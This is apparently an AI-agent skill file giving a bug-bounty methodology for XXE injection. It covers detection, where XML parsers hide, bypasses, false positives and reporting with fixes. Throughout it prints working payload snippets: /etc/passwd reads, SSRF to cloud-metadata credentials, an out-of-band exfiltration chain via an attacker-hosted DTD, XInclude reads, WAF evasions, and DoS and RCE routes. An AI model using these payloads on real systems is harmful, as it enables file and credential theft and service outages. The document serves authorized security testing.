---
name: xxe
description: Use when user input reaches a server-side XML parser - an endpoint that takes an XML/SOAP/SAML/RSS body, a JSON/form endpoint that also tolerates `Content-Type: application/xml`, or a file upload of an XML-based format (SVG, DOCX/XLSX/PPTX, PDF/SVG metadata, GPX/KML, HL7 C-CDA). Covers detecting XXE, classic in-band file read, SSRF (incl. cloud metadata/IMDS and localhost admin services), blind out-of-band exfiltration via parameter entities + an external DTD, error-based exfil (remote DTD and local-DTD reuse when egress is blocked), XInclude when you can't control the DOCTYPE, filter/WAF bypasses (UTF-16/UTF-7, HTML-entity, CDATA-wrap, external/parameter-entity indirection, PUBLIC), DoS (Billion Laughs / Parameter Laughs), escalation to RCE (PHP expect/phar, Java XMLDecoder/Axis-deploy/jar, XSLT), per-parser default-safety (Java/.NET/PHP/Python/libxml2), and reporting. Research/methodology only: it does not send requests to live targets.
---

# XML External Entity (XXE) Injection

Synthesized from ~15 writeups and references (the PortSwigger XXE topic + blind pages, the web-in-security/RUB DTD taxonomy, PayloadsAllTheThings, the YesWeHack and Intigriti guides, HackTricks, the OWASP prevention cheat sheet, Invicti's OOB page, OPSWAT's SVG study, chs.us's CVE corpus, and disclosed findings: drchrono's C-CDA import file read, the DoD/PeopleSoft XXE->SSRF->Axis-deploy->RCE chain (CVE-2017-3548), and Ping Identity's SAML-metadata-import SSRF). Every pattern traces to `sources.md`. Disclosed impact ran from file read to SSRF-to-cloud-creds to full RCE.

**The one idea:** XXE happens when you control some of an XML document that the server parses with a parser that still resolves **DTDs and external entities**. An external entity's value is loaded from a URI, so you can point the parser at a local **file** (`file:///etc/passwd`), an internal **URL** (SSRF), or **your own DTD** (blind exfil). Three questions decide the attack: (1) **Can I introduce a `DOCTYPE`/entity?** If the DOCTYPE is stripped, fall back to **XInclude** inside a single data value. (2) **Is the entity value reflected in the response?** Yes -> classic in-band read/SSRF. No -> it's **blind**: use an external DTD for OOB exfil, or trigger a parsing **error** that embeds the file. (3) **Is egress blocked?** Then use **error-based with a local on-disk DTD**. Detect -> pick the channel (reflected / OOB / error) -> read files or SSRF -> escalate.

**Scope rule:** methodology and guidance only. It does not fire requests at live targets. Real testing needs an authorized, in-scope program. "Confirming" XXE can mean reading real server files, reaching real internal infrastructure (SSRF into localhost/metadata), or running code on production; a Billion-Laughs payload can take a service down. Prove it with the smallest safe payload (read a benign file like `/etc/hostname`, hit your own Collaborator host, extract a bounded proof), never run DoS or OS commands outside an explicit engagement, and never exfiltrate real users' data (see `../../CLAUDE.md`).

**Scope boundary:** this skill is XXE / DTD attacks on an XML parser. **SSRF** reached *via* XXE is covered here at the entity level; the downstream SSRF playbook (metadata endpoints, gopher-to-Redis, redirect/filter bypass) is the `ssrf` skill. **Insecure deserialization** that XXE can trigger (Java XMLDecoder, phar) is adjacent (future skill). **XSLT injection** and client-side XML are noted where they share a sink. General file read via other bugs is path-traversal/LFI (future skill).

## 1. Recognize it

XXE surface is sometimes obvious (the request body is XML) and often hidden (the body is JSON, a form, or an "image"). The tells: an XML/SOAP/SAML body you can edit; an endpoint that accepts a reformatted XML body; an upload of an XML-based format; or a parse error that leaks when you add a DOCTYPE.

Detection probes (notes 01, 03, 04, 05, 11):
- **Reflected-entity test:** define a harmless internal entity and see if it expands - `<!DOCTYPE r [<!ENTITY test "value">]>` then reference `&test;` in a field that echoes back. Expansion = entities are processed; swap to `SYSTEM "file:///etc/hostname"`.
- **OOB probe (blind):** `<!DOCTYPE r [<!ENTITY % x SYSTEM "http://YOUR-COLLAB"> %x;]>` - a DNS/HTTP hit proves the parser resolves external entities even with no reflection. Use **parameter** entities (`%`) if general entities are filtered.
- **Content-type pivot:** on a JSON/form endpoint, switch `Content-Type` to `application/xml` (or `text/xml`) and send a small XML doc; an XML parse error (e.g. "XML document structures must start and end within the same entity") means a parser is now reachable.
- **Test each data node:** real XML has many fields; any one may be the reflected sink. Place the entity reference in each in turn.

## 2. Where it hides

Any input that reaches a server-side XML parser. Full catalog in `references/detection-and-attack-surface.md`.
- **Declared XML / SOAP / RPC** request bodies; **RSS/Atom** feed processors.
- **File uploads** of XML-based formats: **SVG** (image processors/converters - CVE-2020-10799 svglib/lxml), **DOCX/XLSX/PPTX** (ZIP-of-XML; inject `word/document.xml`, `xl/workbook.xml`, `xl/sharedStrings.xml`), PDF/SVG metadata, GPX/KML, **HL7 C-CDA** and other domain imports (note 15).
- **JSON/form endpoints with content negotiation** (Spring/Express/Laravel auto-parse XML on a switched `Content-Type`).
- **SAML / SSO** metadata upload or import-by-URL (notes 12, 19; Spring Security SAML XXE CVE-2023-34034/CVE-2024-22257).
- **"Preview"/conversion/import** features that parse then render parsed content = a ready-made in-band reflection channel.
- Canarytoken tell (note 03): an uploaded office doc that does NOT alert often means a **command-line parser** (Apache POI/openpyxl/EPPlus) with fewer restrictions - a good XXE candidate.

## 3. Test methodology

Detect -> pick a channel -> read/SSRF -> escalate.

1. **Detect** (§1): reflected-entity test, OOB parameter-entity probe, content-type pivot. If you can't control the DOCTYPE (stripped/validated), use **XInclude** in a single data value: `<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></x>` (no DOCTYPE needed; `parse="text"` reads non-XML files).
2. **In-band file read** (notes 01, 05): `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` then `&xxe;` in a reflected node. Files containing `<`/`&` abort the parse - read them via `php://filter/convert.base64-encode/resource=...`, a CDATA-wrap chain, or target a clean file (`/etc/hostname`, `/proc/self/environ`). See `references/file-read-ssrf-and-protocols.md`.
3. **SSRF** (notes 01, 03, 17): `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">` (reflected -> read response; else blind). XXE reaches localhost-bound admin services behind the firewall (PeopleSoft Axis AdminService, note 17). Hand off to the `ssrf` skill for the metadata/gopher playbook.
4. **Blind -> OOB exfil** (notes 02, 08, 11): host an external DTD defining `%file`=target and a dynamic `%eval`->`%exfiltrate SYSTEM 'http://you/?x=%file;'`; in-band `<!DOCTYPE r [<!ENTITY % xxe SYSTEM "http://you/evil.dtd"> %xxe;]>`. Use **FTP** (not HTTP) for newline/large files. See `references/blind-oob-and-error-based.md`.
5. **Blind, egress blocked -> error-based** (notes 02, 03, 05, 11): trigger a `FileNotFoundException`-style error embedding the file (`file:///nonexistent/%file;`). If you can't load a remote DTD, **reuse a local on-disk DTD** (e.g. `/usr/share/xml/fontconfig/fonts.dtd` %constant) and redefine its entity inside a hybrid internal DTD. Enumerate local DTDs by trying to load them and watching for errors.
6. **Escalate** (notes 03, 04, 06, 12, 17): RCE via PHP `expect://`/`phar://`, Java `XMLDecoder`/Axis-service-deploy/`jar:`-write, or user-supplied XSLT (`document()`, Saxon extension functions). A "boring" file read often leaks a credential (`/proc/self/environ`) that unlocks the real primitive (note 12). See `references/escalation-cves-and-reporting.md`.

## 4. Known bypass / evasion patterns

Summary; full list in `references/bypasses-encoding-and-dos.md`.
- **DOCTYPE stripped/blocked -> XInclude** (no DOCTYPE needed), or deliver XML via a different surface (upload, content-type pivot).
- **`&`/general entities filtered -> parameter entities** (`<!ENTITY % x SYSTEM ...> %x;`), referenced only in the DTD.
- **`file://` filtered -> external DTD indirection** so `file://` never appears in the request to the target (it lives in your hosted DTD).
- **Keyword/ASCII filters -> charset change:** UTF-16 or UTF-7 via `iconv` (parser honors BOM/declaration; ASCII WAFs miss it); HTML/char-entity encode the path (`file://&#x2F;etc&#x2F;passwd`).
- **Forbidden chars in target file (`<`,`&`) -> CDATA-wrap** (`%start="<![CDATA[" ... %end="]]>"`) or base64 via `php://filter`.
- **`SYSTEM` filtered -> `PUBLIC`** (`<!ENTITY x PUBLIC "id" "URL">`, near-synonym); PUBLIC-form also carries URL-encoded SSRF payloads (note 17).
- **DoS** (only if the program permits): Billion Laughs, Quadratic Blowup, Parameter Laughs (parameter-entity delayed interpretation sneaks past internal-subset rules).

## 5. Common false positives

- **An entity that doesn't expand** (reflected literally as `&xxe;`) = entities disabled; not XXE. Confirm actual substitution.
- **A parse error alone** proves a parser is reachable, not that external entities resolve - confirm with a reflected internal entity or an OOB hit.
- **Parser is hardened by default:** libxml2 >=2.9, .NET >=4.5.2 (XmlReader family), modern DocumentBuilderFactory with `disallow-doctype-decl`, Python defusedxml - the DOCTYPE may be rejected outright. A rejected DOCTYPE != vulnerable.
- **XInclude/entities may be disabled independently** - test both; one off doesn't mean the other is.
- **OOB blocked by egress** isn't "not vulnerable" - pivot to error-based + local-DTD reuse before concluding safe.
- **A reflected SSRF response** may be the app's own error page, not the fetched content - verify you're seeing the target resource.

## 6. Reporting

Lead with proven impact, smallest safe PoC first. Full guidance in `references/escalation-cves-and-reporting.md`.
- Show the **surface + channel**: where the XML is parsed (declared XML, content-type pivot, SVG/DOCX upload, XInclude) and how you read the result (reflected node, OOB callback, or error message).
- Prove with the least-damaging payload: read `/etc/hostname` or a bounded file, or a single OOB callback to your host - not a full `/etc/passwd` dump or a DoS.
- State the **escalation path**: file read -> SSRF (name the internal target: metadata/IMDS, localhost admin) -> (if reachable) RCE route (expect/phar/XMLDecoder/Axis/XSLT) or credential chain (`/proc/self/environ` -> service token). Name the parser/stack so triage can reproduce.
- Give the precise fix: disable DTDs (`disallow-doctype-decl`), disable external general + parameter entities and external DTD loading, disable XInclude, restrict external access in XSLT/schema processing, and treat an unsupported security setting as a hard failure (don't parse). Point to the OWASP per-parser snippet.

## 7. Sources

See `sources.md` for the full list (~15 writeups/references, with the extracted-note links).
